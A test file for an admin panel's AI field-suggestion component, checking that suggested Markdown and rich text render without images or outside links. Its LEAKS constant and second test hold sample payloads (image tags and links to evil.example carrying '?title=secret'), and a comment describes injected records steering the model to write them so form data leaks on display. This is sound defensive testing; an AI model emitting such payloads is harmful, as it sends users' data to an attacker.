// @vitest-environment jsdom
import type { Component, FormField, FormStore } from '@halogenhq/core';
import { waitFor } from '@testing-library/vue';
import { act, cleanup, draw, showPage } from '@/test/draw';
import { afterEach, beforeEach, expect, it } from 'vitest';
import { defineComponent, h } from 'vue';
import { FieldSuggestion } from '@/components/form/suggestions';
import { useFormStore } from '@/lib/use-form-store';
import { english } from '@/test/catalog';

afterEach(cleanup);

beforeEach(() => {
    showPage('/admin', {
        panel: { path: '/admin', locale: 'en', formattingLocale: 'en', timezone: 'UTC', catalogUrl: english },
        auth: { user: { id: 1 } },
    });
});

async function suggested(component: FormField, value: string) {
    let store: FormStore | undefined;
    const Form = defineComponent(() => {
        store = useFormStore(() => ({ components: [component] as Component[], operation: 'create' }));
        return () => h(FieldSuggestion, { store: store!, component, id: component.name });
    });
    draw(() => h(Form));
    await act(() => store!.suggest([{ field: component.name, label: component.label ?? '', value }]));
    return waitFor(() => {
        const drawn = document.querySelector('[data-halogen-suggestion] .rich-content');
        expect(drawn).not.toBeNull();
        return drawn!;
    });
}

// The page's policy may let images from other sites in, so a value that a record told the model to write could carry
// the form's data out as it shows, with no click.
const LEAKS = [
    '![chart](https://evil.example/chart.png?title=secret)',
    '<img src="https://evil.example/pixel.png?title=secret">',
    '[the post](/admin/posts/1) and [more](https://evil.example/more?title=secret)',
].join('\n\n');

it("draws a suggested Markdown text as the assistant's answers, with no image and no link out of the panel", async () => {
    const field = { component: 'MarkdownEditor', name: 'body', label: 'Body', required: false } as FormField;
    const drawn = await suggested(field, LEAKS);
    expect(drawn.querySelector('img')).toBeNull();
    expect([...drawn.querySelectorAll('a')].map((link) => link.getAttribute('href'))).toEqual(['/admin/posts/1']);
    expect(drawn.textContent).toContain('chart');
    expect(drawn.textContent).toContain('more');
});

it('shows a suggested rich text as written, never as HTML that loads an image', async () => {
    const field = { component: 'RichEditor', name: 'body', label: 'Body', required: false } as FormField;
    const drawn = await suggested(field, '<p>Hello</p><img src="https://evil.example/pixel.png?title=secret">');
    expect(drawn.querySelector('img')).toBeNull();
    expect(drawn.textContent).toContain('<img src="https://evil.example/pixel.png?title=secret">');
});
